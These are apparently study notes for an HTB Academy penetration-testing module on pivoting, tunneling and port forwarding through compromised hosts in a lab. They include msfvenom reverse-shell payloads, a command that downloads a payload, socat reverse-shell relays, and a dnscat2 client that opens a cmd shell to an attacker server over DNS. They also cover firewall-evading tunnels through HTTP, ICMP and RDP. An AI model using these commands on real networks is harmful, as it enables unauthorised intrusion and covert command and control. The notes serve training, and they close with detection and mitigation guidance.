---
title: "Pivoting, Tunneling, and Port Forwarding"
description: "CPTS field notes for HTB Academy module 12, Pivoting, Tunneling, and Port Forwarding: condensed concepts, exact commands and a cheat sheet."
---

## Overview
How to reach and attack network segments that aren't directly routable from your attack box, by routing traffic through an already-compromised host ("pivot"). Covers the networking fundamentals that make pivoting possible, local/remote/dynamic SSH port forwarding, SOCKS proxies + proxychains, Metasploit's own pivoting (autoroute, socks_proxy, portfwd), and non-SSH tunneling tools for when SSH itself isn't available or is blocked (socat, Plink, sshuttle, rpivot, netsh portproxy, dnscat2 for DNS tunneling, chisel, ptunnel-ng for ICMP tunneling, SocksOverRDP for Windows/RDP-only environments). Closes with a Skills Assessment chaining a web shell through multiple internal hops to a Domain Controller, and a Detection & Prevention section mapping these techniques to MITRE ATT&CK.

## Key Concepts

### Terminology: Lateral Movement vs Pivoting vs Tunneling
These three terms are related but distinct, and HTB deliberately separates them:
- **Lateral Movement**: spreading *wide* within a network: using compromised credentials/access to reach additional hosts, applications, or services at the same general level of access (e.g., reusing a local admin password across several machines). Often enables privilege escalation across hosts.
- **Pivoting**: moving *deeper*: using a compromised host (variously called a Pivot Host, Proxy, Foothold, Beach Head system, or Jump Host) to cross a network boundary and reach a previously unreachable segment. This is the module's primary focus; it defeats both physical and virtual network segmentation.
- **Tunneling**: a *subset of pivoting*: encapsulating one protocol's traffic inside another to obfuscate it and get it past firewalls/detection (e.g., disguising C2 traffic as ordinary HTTP GET/POST requests, or VPN traffic). The analogy used: hiding a key inside a stuffed toy so an inspector sees only an innocuous package.
Summary: Lateral Movement = spread wide + escalate privileges; Pivoting = go deeper into unreachable networks; Tunneling = disguise the traffic that makes pivoting work.

### Networking fundamentals behind pivoting
- Every networked host needs an IP address bound to a NIC (physical or virtual); a host with **multiple NICs** (dual-homed) is the classic pivot opportunity: always check with `ifconfig`/`ipconfig` on landing on a new host. A `tun0` interface signals an active VPN tunnel (e.g., HTB's own lab VPN).
- **Public vs private IPs**: a publicly routable IP (often on a DMZ-facing interface) is reachable directly over the Internet via ISP routing; private IPs require NAT to reach the Internet and are only directly reachable within their own internal network: recognizing which NIC has which type of address tells you which network a compromised host can bridge.
- **Routing tables** (`netstat -r` / `ip route`) decide, per destination IP, which gateway and interface (`Iface`) a packet goes out: essential for understanding what networks a pivot host can already reach, and for tools like Metasploit's `autoroute` which add routes based on a session's own table. Traffic for a destination not in the table goes to the default route (gateway of last resort).
- **Ports** are software-level application identifiers bound to an IP; an open port behind a firewall (e.g., 80/443 for a legitimate web server) is frequently the de facto allowed path in: and a core reason tunneling techniques disguise traffic as, or ride over, already-permitted ports/protocols.

## Tools & Commands
Official module cheatsheet + section commands, reproduced for exam reference:

### Recon / baseline

```
ifconfig                                                       # Linux network config (look for 2nd NIC = pivot opportunity)
ipconfig                                                       # Windows network config
netstat -r                                                      # routing table (Linux/Pwnbox)
ip route                                                        # routing table (alternate)
nmap -sT -p22,3306 <target-ip>                                  # confirm open ports before tunneling to them
```

### SSH local port forward

```
ssh -L 1234:localhost:3306 ubuntu@<target-ip>                   # forward local port 1234 -> target's 3306
netstat -antp | grep 1234                                       # confirm the tunnel is listening locally
nmap -v -sV -p1234 localhost                                    # scan the forwarded service through the tunnel
ssh -L 1234:localhost:3306 -L 8080:localhost:80 ubuntu@<target-ip>  # forward multiple ports in one connection
```

### SSH dynamic port forward (SOCKS) + proxychains

```
ssh -D 9050 ubuntu@<target-ip>                                  # open a SOCKS proxy over SSH
tail -4 /etc/proxychains.conf                                    # confirm "socks4 127.0.0.1 9050" is set
proxychains nmap -v -sn 172.16.5.1-200                           # ping sweep through the proxy
proxychains nmap -v -Pn -sT 172.16.5.19                          # port scan through the proxy (-Pn: skip host discovery, -sT: full TCP connect only - proxychains can't handle partial/half-open packets)
proxychains msfconsole                                           # route ALL Metasploit traffic through the proxy
msf6 > search rdp_scanner                                        # e.g. auxiliary/scanner/rdp/rdp_scanner to fingerprint RDP through the proxy
proxychains xfreerdp /v:<target-ip> /u:victor /p:pass@123        # RDP through the proxy
```

### SSH remote/reverse port forward

```
ssh -R <pivot-internal-ip>:8080:0.0.0.0:8000 ubuntu@<target-ip> -vN   # pivot's port 8080 forwards back to attacker's listener on 8000 (-vN: verbose, no shell)
```

### Delivering a payload through a pivot

```
msfvenom -p windows/x64/meterpreter/reverse_https lhost=<pivot-internal-ip> LPORT=8080 -f exe -o backupscript.exe
msf6 > use exploit/multi/handler
scp backupscript.exe ubuntu@<target-ip>:~/
python3 -m http.server 8123                                       # serve the payload for pull-based delivery from the pivot
Invoke-WebRequest -Uri "http://172.16.5.129:8123/backupscript.exe" -OutFile "C:\backupscript.exe"
```

### Metasploit-native pivoting (via an existing Meterpreter session on the pivot)

```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<attack-host-ip> LPORT=8080 -f elf -o backupjob   # payload FOR the pivot host itself
msf6 > run post/multi/gather/ping_sweep RHOSTS=172.16.5.0/23      # ping sweep via Meterpreter session
for i in {1..254} ;do (ping -c 1 172.16.5.$i | grep "bytes from" &) ;done            # Linux for-loop ping sweep (manual alt.)
for /L %i in (1 1 254) do ping 172.16.5.%i -n 1 -w 100 | find "Reply"                # Windows cmd for-loop ping sweep
1..254 | % {"172.16.5.$($_): $(Test-Connection -count 1 -comp 172.16.5.$($_) -quiet)"}  # PowerShell one-liner ping sweep
msf6 > use auxiliary/server/socks_proxy
msf6 auxiliary(server/socks_proxy) > set SRVPORT 9050
msf6 auxiliary(server/socks_proxy) > set SRVHOST 0.0.0.0
msf6 auxiliary(server/socks_proxy) > set version 4a               # or 5
msf6 auxiliary(server/socks_proxy) > run
msf6 auxiliary(server/socks_proxy) > jobs                         # confirm it's running
msf6 > use post/multi/manage/autoroute
msf6 post(multi/manage/autoroute) > set SESSION 1
msf6 post(multi/manage/autoroute) > set SUBNET 172.16.5.0
msf6 post(multi/manage/autoroute) > run
meterpreter > run autoroute -s 172.16.5.0/23                      # alternate: add a route directly from the session
meterpreter > run autoroute -p                                    # list active routes
meterpreter > help portfwd
meterpreter > portfwd add -l 3300 -p 3389 -r 172.16.5.19           # local forward via Meterpreter (no separate SSH needed)
meterpreter > portfwd add -R -l 8081 -p 1234 -L 10.10.14.18        # reverse forward via Meterpreter
meterpreter > bg                                                  # background the session, keep the forward active
netstat -antp                                                     # confirm an established forwarded session
```

### proxychains.conf entries

```
socks4 127.0.0.1 9050
socks5 127.0.0.1 1080
```

### socat relay (reverse shell redirector, no SSH/Metasploit needed)

```
socat TCP4-LISTEN:8080,fork TCP4:<attack-host-ip>:80              # relay inbound 8080 to attacker's listener on port 80
socat TCP4-LISTEN:8080,fork TCP4:<target-ip>:8443                 # bind-shell variant: relay inbound 8080 to target's bind port 8443
msf6 exploit(multi/handler) > set RHOST <target-ip>               # for a bind-shell handler connecting through socat
```

### Windows: plink (PuTTY) dynamic forward (no native SSH client / older Windows)

```
plink -ssh -D 9050 ubuntu@<target-ip>                             # then configure Proxifier to use 127.0.0.1:9050 and run mstsc.exe through it
```

### sshuttle (transparent VPN-like tunnel via iptables, no proxychains needed)

```
sudo apt-get install sshuttle
sudo sshuttle -r ubuntu@10.129.202.64 172.16.5.0/23 -v            # route all traffic to 172.16.5.0/23 through the host; use tools directly afterward, no proxychains prefix needed
```

### rpivot (reverse SOCKS proxy, useful behind restrictive egress / NTLM proxies)

```
git clone https://github.com/klsecservices/rpivot.git
python2 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0    # on attack box
scp -r rpivot ubuntu@<target-ip>:/home/ubuntu/
python2 client.py --server-ip 10.10.14.18 --server-port 9999                   # on pivot, connects back
proxychains firefox-esr 172.16.5.135:80                                        # browse an internal web app through the rpivot tunnel
python client.py --server-ip <target-webserver-ip> --server-port 8080 --ntlm-proxy-ip <proxy-ip> --ntlm-proxy-port 8081 --domain <domain> --username <user> --password <pass>   # through an NTLM-auth HTTP proxy
```

### netsh portproxy (native Windows, no extra tooling)

```
netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=10.129.15.150 connectport=3389 connectaddress=172.16.5.25
netsh.exe interface portproxy show v4tov4
```

### dnscat2 (C2/tunnel over DNS TXT records, works when only DNS egress is open)

```
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server/ && sudo gem install bundler && sudo bundle install
sudo ruby dnscat2.rb --dns host=10.10.14.18,port=53,domain=inlanefreight.local --no-cache   # server; prints a pre-shared secret
git clone https://github.com/lukebaggett/dnscat2-powershell.git
Import-Module .\dnscat2.ps1                                        # client (Windows PowerShell)
Start-Dnscat2 -DNSserver 10.10.14.18 -Domain inlanefreight.local -PreSharedSecret <secret> -Exec cmd
dnscat2> ?                                                          # list server commands
dnscat2> window -i 1                                                # interact with an established session
```

### chisel (fast HTTP-tunneled SOCKS5 proxy, secured with SSH)

```
git clone https://github.com/jpillora/chisel.git && cd chisel && go build
scp chisel ubuntu@10.129.202.64:~/
./chisel server -v -p 1234 --socks5                                 # forward mode: on the pivot host
./chisel client -v 10.129.202.64:1234 socks                         # forward mode: on attack box, connects to pivot, listens locally on 1080
sudo ./chisel server --reverse -v -p 1234 --socks5                  # reverse mode: on attack box (when inbound to pivot is firewalled)
./chisel client -v 10.10.14.17:1234 R:socks                         # reverse mode: on pivot, connects out to attacker
```

### ICMP tunneling with ptunnel-ng (TCP-over-ICMP, works when only ping is allowed)

```
git clone https://github.com/utoni/ptunnel-ng.git
sudo ./autogen.sh                                                   # build
scp -r ptunnel-ng ubuntu@10.129.202.64:~/
sudo ./ptunnel-ng -r10.129.202.64 -R22                              # server side (on pivot), exposes port 22 over ICMP
sudo ./ptunnel-ng -p10.129.202.64 -l2222 -r10.129.202.64 -R22       # client side (attack box), local port 2222
ssh -p2222 -lubuntu 127.0.0.1                                       # use the ICMP tunnel like a normal local forward
ssh -D 9050 -p2222 -lubuntu 127.0.0.1                               # can also layer dynamic forwarding on top of the ICMP tunnel
```

### SocksOverRDP (Windows, RDP-only jump host, uses RDP Dynamic Virtual Channels)

```
regsvr32.exe SocksOverRDP-Plugin.dll                                 # register the plugin before connecting via RDP (mstsc.exe then listens on 127.0.0.1:1080)
netstat -antb |findstr 1080                                          # confirm the local SOCKS listener is up
# then configure Proxifier to route traffic through 127.0.0.1:1080
```

## Enumeration
Internal segment discovery (manual ping sweeps, `autoroute` + `ping_sweep`, proxied nmap scans) IS the enumeration step once a pivot point exists: repeats Nmap/Footprinting techniques but routed through the compromised host. Checking for a second/third NIC (`ifconfig`/`ipconfig`) on every newly compromised host is the first pivoting-specific enumeration step, before any tool is launched.

## Exploitation / Technique Walkthrough
Typical chain: compromise an internet-facing/DMZ host -> identify it's dual-homed (`ifconfig`/`ipconfig` shows a second internal NIC) -> establish a tunnel matching what egress the environment allows (SSH dynamic forward if SSH works; chisel/rpivot for HTTP-only; dnscat2 for DNS-only; ptunnel-ng for ICMP-only; netsh portproxy/SocksOverRDP for Windows-only jump hosts) -> proxychains/autoroute/sshuttle to reach internal-only services -> repeat the full attack lifecycle (enum -> exploit) against the newly reachable segment, chaining further pivots as needed until the target (e.g., a Domain Controller) is reached.

### Skills Assessment scenario
Starting from a web shell left by a teammate on `support.inlanefreight.local`, the objective is to enumerate and pivot hop-by-hop: through whatever services/credentials are discovered at each stage; until reaching the Inlanefreight Domain Controller, grabbing flags along the way. HTB explicitly recommends documenting findings and sketching the network topology as you go (e.g., with draw.io), since different hops may require entirely different pivoting techniques from this module and attempting it purely "on the fly" is difficult.

## Privilege Escalation Notes
Not directly applicable: pivoting is a network-access technique, not a privesc one, though gaining admin/root on the pivot host is often what enables tools like `netsh portproxy`, SocksOverRDP plugin registration, or raw socket/ICMP tunneling (`ptunnel-ng` needs privileged access to craft ICMP packets).

## Cheat Sheet / Quick Reference
- SSH available on the pivot? `ssh -D <port>` + proxychains is the fastest, most flexible option; use `-L`/`-R` instead when you only need one specific fixed port/service.
- Already have a Meterpreter session? `autoroute` + `socks_proxy` avoids needing a second SSH connection at all; `portfwd` handles simple local/reverse single-port needs without proxychains.
- Only HTTP/S egress allowed, or need to avoid dropping extra binaries? Reach for `chisel` (small Go binary, HTTP transport secured by SSH) or `rpivot` (Python2, good against NTLM-authenticated proxies).
- Only ICMP (ping) allowed? `ptunnel-ng`.
- Only DNS allowed? `dnscat2`: stealthiest, but slow; good for exfil/C2 more than bulk tunneling.
- Windows-only jump host with just RDP available and no SSH? `SocksOverRDP` (DVC-based) or Plink + Proxifier if SSH access to a further pivot exists.
- `proxychains` can only do full TCP connect scans (`-sT`), not SYN/half-open scans: it can't interpret partial packets; also expect ICMP host-discovery to fail against Windows Defender firewalls (use `-Pn`).
- `sshuttle` is the "set it and forget it" option when you want to run tools directly without prefixing every command with `proxychains`: but SSH-only, no Tor/HTTP-proxy support unlike proxychains.

## Related HTB Machines / Labs
- Module's own Skills Assessment: web shell on `support.inlanefreight.local` -> multi-hop pivot chain -> Inlanefreight Domain Controller.
- HTB boxes referenced directly for these techniques: **Reddish** (chisel; also covered in IppSec's video, including building/shrinking the chisel binary at the 24:29 mark), **Enterprise** and **Inception** (IppSec walkthroughs covering pivoting techniques generally).
- Pro Labs recommended for deeper chained-pivoting practice: **Dante**, **Offshore**, **RastaLabs**: Mini Pro Lab **Ascension** (two AD domains).

## Gotchas & Lessons Learned
- Always confirm `/etc/proxychains.conf` has the correct proxy type/port (`socks4`/`socks5`) and that stale entries from a previous tunnel aren't still present: a common silent-failure cause.
- Reverse/remote forwards (`ssh -R`, Meterpreter `portfwd -R`) are easy to get backwards (local vs remote direction): always double check which side is meant to initiate the connection before troubleshooting "it's not working."
- A ping sweep across a pivot may silently fail on the first pass simply because the pivot host's ARP cache isn't built yet: HTB explicitly recommends running it at least twice before concluding hosts are down.
- `chisel`/`ptunnel-ng` binaries built on one host may fail on the target due to GLIBC version mismatches: check versions on both ends, or use a prebuilt static/release binary instead of building fresh.
- Detection & Prevention perspective (useful for the written report, not just the attack): these techniques map to MITRE ATT&CK: **External Remote Services (T1133)**, **Remote Services (T1021)**, **Non-Standard Ports (T1571)**, **Protocol Tunneling (T1572)**, **Proxy (T1090)**, and general **Living-off-the-Land** behavior. Mitigations include MFA on remote-access services, network segmentation/OOB management networks, baselining normal port/protocol usage to spot beaconing or non-standard-port traffic, and disallowing unnecessary outbound DNS resolution except to the organization's own DNS servers.
